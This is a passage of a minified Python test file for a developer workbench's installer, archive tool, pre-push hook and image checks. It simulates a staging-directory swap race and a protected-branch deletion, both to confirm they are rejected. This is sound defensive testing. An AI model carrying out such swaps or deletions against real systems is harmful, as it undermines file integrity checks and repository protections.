 f=tmp_path;c=f/'h1';_fast_no_orca(c);g=_ec(c);a=c/'.agents/skills/cross-review';a.mkdir(parents=True);(a/'SKILL.md').write_text('# Pre-existing custom skill\n');assert _run_t([str(REPO/'install.sh')],g).returncode!=0 and(a/'SKILL.md').read_text()=='# Pre-existing custom skill\n';d=f/'h2';_fast_no_orca(d);e=_ec(d);_inst_ok(e);b=d/'.agents/skills/cross-review';(b/'SKILL.md').write_text('# User customized after install\n');assert _run_t([str(REPO/'install.sh')],e).returncode!=0 and(b/'SKILL.md').read_text()=='# User customized after install\n';h=_run_t([str(REPO/'install.sh'),'uninstall'],e);assert h.returncode==0 and(b/'SKILL.md').read_text()=='# User customized after install\n'

def test_fast_r47_archive_noreplace_and_empty_dest_post_verify(tmp_path):
 tp=tmp_path;am=_load_script('arch_r47',REPO/'bin'/'wb-archive-lab')
 for mode in('new_dest','empty_dest'):
  sub=tp/mode;v=sub/'vault';(v/'Plans').mkdir(parents=True);s=sub/'s';s.mkdir();(s/'ok.txt').write_text('NEW\n');d=v/'Plans/d'
  if mode=='empty_dest':d.mkdir()
  rg=sub/'rg';rg.mkdir();(rg/'evil.txt').write_text('UNSCANNED\n');st=sub/'st'
  def _swap_pre_pub(sr=st/'archive-stage',pk=sub/'pk',r=rg):
   stgs=[p for p in sr.iterdir()if '.wb-stage-' in p.name];assert len(stgs)==1;os.rename(stgs[0],pk);os.rename(r,stgs[0])
  old_e={k:os.environ.get(k)for k in('HOME','VAULT_DIR','FACTORIO_WB_STATE')};os.environ.update({'HOME':str(sub),'VAULT_DIR':str(v),'FACTORIO_WB_STATE':str(st)})
  try:rc=am.main([str(s),str(d)],_at_exchange_syscall_hook=_swap_pre_pub)
  finally:
   for k,val in old_e.items():
    if val is None:os.environ.pop(k,None)
    else:os.environ[k]=val
  assert rc==2 and(not list(v.rglob('evil.txt')))

def test_fast_r47_protected_branch_delete_and_adapter_dup_fields(tmp_path:Path):
 c=tmp_path;import sys as _sys
 if str(REPO/'lib')not in _sys.path:_sys.path.insert(0,str(REPO/'lib'))
 import wbverify as _wbv;a=_load_script('wbr_r47',REPO/'bin'/'wb-run');b=REAL_GIT;e=_ec(c);r=c/'r';_g(b,c,e,'init','-q','-b','main',str(r));_g(b,r,e,'config','user.email','t@e.com');_g(b,r,e,'config','user.name','T');(r/'a').write_text('1');_gac(r,e,'c','a');ho=_run_t([b,'-C',str(r),'rev-parse','HEAD'],e).stdout.strip()
 assert _wbv.evaluate_workbench_pre_push(str(r),f"(delete) {'0'*40} refs/heads/main {ho}\n".encode(),env=dict(e,REVIEW_SKIP='try'))[0]!=0
 assert _wbv.evaluate_workbench_pre_push(str(r),f"(delete) {'0'*40} refs/heads/feat/old {ho}\n".encode(),env=e)[0]==0
 assert a.verify_adapter_records('bevy-vulkan',a.extract_selected_adapter_records('SELECTED_ADAPTER: name="RTX" device_type=DiscreteGpu device_type=Cpu backend=Vulkan'))[0]is False
 assert a.verify_adapter_records('bevy-vulkan',a.extract_selected_adapter_records('INFO bevy_render::renderer: AdapterInfo { name: "RTX", device_type: DiscreteGpu, device_type: Cpu, backend: Vulkan }'))[0]is False

def test_fast_r47_apng_multiframe_gif_and_clean_blob_cache(tmp_path):
 tp=tmp_path;import struct,zlib;cr=_load_script('cr_r47',REPO/'bin'/'cross-review')
 def _ch(t,d):
  return struct.pack('>I',len(d))+t+d+struct.pack('>I',zlib.crc32(t+d)&4294967295)
 _c=tp/'a.png';_c.write_bytes(b'\x89PNG\r\n\x1a\n'+_ch(b'IHDR',struct.pack('>IIBBBBB',1,1,8,2,0,0,0))+_ch(b'acTL',struct.pack('>II',2,0))+_ch(b'IDAT',zlib.compress(b'\x00\x11"3'))+_ch(b'IEND',b''));_a=False
 try:cr.prepare_visual_attachments([],[str(_c)])
 except ValueError:_a=True
 assert _a;frm=b','+struct.pack('<HHHHB',0,0,1,1,0)+b'\x02\x02D\x01\x00';_d=tp/'a.gif';_d.write_bytes(b'GIF89a'+struct.pack('<HHBBB',1,1,0,0,0)+frm+frm+b';');_b=False
 try:cr.prepare_visual_attachments([],[str(_d)])
 except ValueError:_b=True
 assert _b
